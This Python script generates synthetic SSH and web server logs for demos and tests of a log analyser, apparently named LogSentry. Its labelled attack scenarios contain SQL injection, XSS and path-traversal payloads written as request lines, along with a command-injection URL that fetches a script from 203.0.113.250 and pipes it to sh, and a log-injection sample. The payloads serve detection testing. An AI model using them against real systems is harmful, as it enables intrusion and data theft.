"""Generate synthetic auth.log and access.log files for demos and tests.

Every address comes from the documentation ranges reserved by RFC 5737
(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24) and every host name uses
example.com, so the demo data points at nobody real.

Usage:  python scripts/generate_demo_logs.py [OUT_DIR]   (default: examples/)
"""

from __future__ import annotations

import random
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

SEED = 1337
YEAR = 2026
START = datetime(YEAR, 12, 14, 8, 0, 0, tzinfo=timezone.utc)
HOST = "web01"

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
]
PAGES = ["/", "/products", "/products/42", "/about", "/contact", "/blog", "/blog/secure-your-server",
         "/static/app.css", "/static/app.js", "/static/logo.png", "/api/products?page=2", "/cart"]
USERNAMES = ["admin", "test", "oracle", "ubuntu", "postgres", "user", "guest", "ftpuser", "pi",
             "git", "deploy1", "support", "mysql", "dev", "jenkins"]


class Writer:
    def __init__(self) -> None:
        self.auth: list[tuple[datetime, str]] = []
        self.access: list[tuple[datetime, str]] = []
        self.pid = 4000

    # sshd lines -----------------------------------------------------------
    def sshd(self, ts: datetime, msg: str) -> None:
        self.pid += 1
        stamp = ts.strftime("%b %d %H:%M:%S").replace(" 0", "  ", 1) if ts.day < 10 else ts.strftime("%b %d %H:%M:%S")
        self.auth.append((ts, f"{stamp} {HOST} sshd[{self.pid}]: {msg}"))

    def other(self, ts: datetime, prog: str, msg: str) -> None:
        self.auth.append((ts, f"{ts.strftime('%b %d %H:%M:%S')} {HOST} {prog}: {msg}"))

    def fail(self, ts, ip, user, invalid=False):
        port = random.randint(30000, 65000)
        if invalid:
            self.sshd(ts, f"Invalid user {user} from {ip} port {port}")
            self.sshd(ts + timedelta(seconds=1),
                      f"Failed password for invalid user {user} from {ip} port {port} ssh2")
        else:
            self.sshd(ts, f"Failed password for {user} from {ip} port {port} ssh2")

    def accept(self, ts, ip, user, method="publickey"):
        port = random.randint(30000, 65000)
        suffix = ": ED25519 SHA256:Qm9ndXNLZXlGb3JEZW1vT25seQ" if method == "publickey" else ""
        self.sshd(ts, f"Accepted {method} for {user} from {ip} port {port} ssh2{suffix}")

    # access lines ---------------------------------------------------------
    def http(self, ts, ip, method, target, status, ua, size=None, ref="-"):
        size = size if size is not None else (random.randint(300, 25000) if status < 400 else 162)
        stamp = ts.strftime("%d/%b/%Y:%H:%M:%S +0000")
        self.access.append((ts, f'{ip} - - [{stamp}] "{method} {target} HTTP/1.1" {status} {size} "{ref}" "{ua}"'))

    def save(self, out: Path) -> None:
        out.mkdir(parents=True, exist_ok=True)
        (out / "auth.log").write_text("\n".join(l for _, l in sorted(self.auth, key=lambda x: x[0])) + "\n")
        (out / "access.log").write_text("\n".join(l for _, l in sorted(self.access, key=lambda x: x[0])) + "\n")


def build() -> Writer:
    random.seed(SEED)
    w = Writer()

    # Normal life on the server ------------------------------------------------
    for day in range(3):
        base = START + timedelta(days=day)
        w.accept(base + timedelta(minutes=5), "192.0.2.10", "deploy")
        w.other(base + timedelta(minutes=5, seconds=1), "sudo",
                "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx")
        w.other(base + timedelta(hours=1), "CRON[2211]", "pam_unix(cron:session): session opened for user root(uid=0)")
        for _ in range(400):
            ts = base + timedelta(seconds=random.randint(0, 36000))
            ip = f"192.0.2.{random.randint(20, 60)}"
            w.http(ts, ip, "GET", random.choice(PAGES), random.choice([200] * 12 + [304, 404]),
                   random.choice(BROWSERS), ref="https://www.example.com/")
        # an admin who mistypes once: must NOT be flagged
        t = base + timedelta(hours=9)
        w.fail(t, "192.0.2.11", "alice")
        w.accept(t + timedelta(seconds=20), "192.0.2.11", "alice")
        # a few logins on the shop's login form: normal use
        for _ in range(6):
            ts = base + timedelta(seconds=random.randint(0, 36000))
            w.http(ts, f"192.0.2.{random.randint(20, 60)}", "POST", "/login", 302, random.choice(BROWSERS))

    # 1. SSH brute force that ends in a successful password login (CRITICAL) ---
    t = START + timedelta(days=1, hours=2, minutes=13)
    for i in range(180):
        w.fail(t + timedelta(seconds=i * 2), "203.0.113.45", "root")
    for i, user in enumerate(["admin", "ubuntu", "test"]):
        for j in range(15):
            w.fail(t + timedelta(minutes=6, seconds=i * 40 + j * 2), "203.0.113.45", user, invalid=user != "ubuntu")
    w.fail(t + timedelta(minutes=9), "203.0.113.45", "ubuntu")
    w.accept(t + timedelta(minutes=9, seconds=4), "203.0.113.45", "ubuntu", method="password")

    # 2. Username enumeration from a scanner box -----------------------------
    t = START + timedelta(days=0, hours=14)
    for i, user in enumerate(USERNAMES):
        w.fail(t + timedelta(seconds=i * 3), "198.51.100.23", user, invalid=True)

    # 3. Distributed spraying against "admin" from many addresses -------------
    t = START + timedelta(days=2, hours=1)
    for i in range(8):
        for j in range(3):
            w.fail(t + timedelta(minutes=i * 7 + j), f"198.51.100.{100 + i}", "admin", invalid=True)

    # 4. Direct root login with a key from the office (config weakness) -------
    w.accept(START + timedelta(days=2, hours=4), "192.0.2.12", "root")

    # 5. ffuf content discovery that finds .env and a backup ------------------
    t = START + timedelta(days=0, hours=16, minutes=2)
    ffuf_ua = "Fuzz Faster U Fool v2.1.0-dev"
    words = ["admin", "backup", "old", "test", "dev", "api", "uploads", "private", "cgi-bin", "panel"]
    for i in range(260):
        path = f"/{random.choice(words)}{random.randint(1, 999)}"
        w.http(t + timedelta(milliseconds=i * 400), "192.0.2.77", "GET", path, 404, ffuf_ua)
    w.http(t + timedelta(seconds=110), "192.0.2.77", "GET", "/.env", 200, ffuf_ua, size=612)
    w.http(t + timedelta(seconds=111), "192.0.2.77", "GET", "/.git/config", 403, ffuf_ua)
    w.http(t + timedelta(seconds=112), "192.0.2.77", "GET", "/backup.sql.gz", 200, ffuf_ua, size=884213)

    # 6. sqlmap against the product API ---------------------------------------
    t = START + timedelta(days=1, hours=11)
    sqlmap_ua = "sqlmap/1.8.2#stable (https://sqlmap.org)"
    payloads = [
        "/api/products?id=1%27%20AND%201%3D1--%20-",
        "/api/products?id=1%20UNION%20ALL%20SELECT%20NULL,NULL,NULL--%20-",
        "/api/products?id=1%27%20AND%20SLEEP(5)--%20-",
        "/api/products?id=1%20AND%20EXTRACTVALUE(1,CONCAT(0x7e,version()))",
        "/api/products?id=1%27%20UNION%20SELECT%20table_name,2,3%20FROM%20information_schema.tables--%20-",
    ]
    for i in range(40):
        status = 500 if i % 5 == 3 else 200 if i % 7 == 0 else 400
        w.http(t + timedelta(seconds=i * 3), "203.0.113.99", "GET", payloads[i % len(payloads)], status, sqlmap_ua)

    # 7. XSS probing through the search box ----------------------------------
    t = START + timedelta(days=2, hours=10)
    for i, p in enumerate(["%3Cscript%3Ealert(1)%3C/script%3E", "%22%3E%3Csvg/onload%3Dalert(document.cookie)%3E",
                           "javascript:alert(1)", "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"]):
        w.http(t + timedelta(seconds=i * 9), "198.51.100.200", "GET", f"/search?q={p}", 200, random.choice(BROWSERS))

    # 8. Path traversal / LFI and command injection ---------------------------
    t = START + timedelta(days=1, hours=20)
    bot = "Mozilla/5.0 zgrab/0.x"
    for i, p in enumerate(["/download?file=../../../../etc/passwd", "/index.php?page=php://filter/convert.base64-encode/resource=index",
                           "/static/..%2f..%2f..%2fetc%2fshadow", "/cgi-bin/ping?host=127.0.0.1;cat%20/etc/passwd",
                           "/api/tools?cmd=$(curl%20http://203.0.113.250/x.sh|sh)"]):
        w.http(t + timedelta(seconds=i * 5), "203.0.113.150", "GET", p, 404 if i != 0 else 200, bot)

    # 9. Login brute force over HTTP on WordPress -----------------------------
    t = START + timedelta(days=0, hours=3)
    for i in range(65):
        w.http(t + timedelta(seconds=i * 2), "198.51.100.66", "POST", "/wp-login.php", 200,
               "Mozilla/5.0 (Windows NT 6.1; rv:60.0) Gecko/20100101 Firefox/60.0")

    # 10. Request flood ------------------------------------------------------
    t = START + timedelta(days=2, hours=18)
    for i in range(520):
        w.http(t + timedelta(milliseconds=i * 100), "203.0.113.200", "GET", "/", 200, "python-requests/2.32.3")

    # Log injection attempt: the username contains a fake "from IP" part.
    # LogSentry must attribute it to the real source at the end of the line.
    w.sshd(START + timedelta(days=1, hours=5),
           "Failed password for invalid user x from 192.0.2.10 port 22 from 203.0.113.66 port 40022 ssh2")

    # Junk that a parser must survive
    w.auth.append((START + timedelta(days=1), "this line is not syslog"))
    w.access.append((START + timedelta(days=1), '203.0.113.31 - - [15/Dec/2026:00:00:01 +0000] "\\x16\\x03\\x01\\x00\\xa5" 400 166 "-" "-"'))
    w.access.append((START + timedelta(days=1), "garbage line"))
    return w


def main() -> None:
    out = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).resolve().parent.parent / "examples"
    build().save(out)
    print(f"wrote {out / 'auth.log'} and {out / 'access.log'}")


if __name__ == "__main__":
    main()
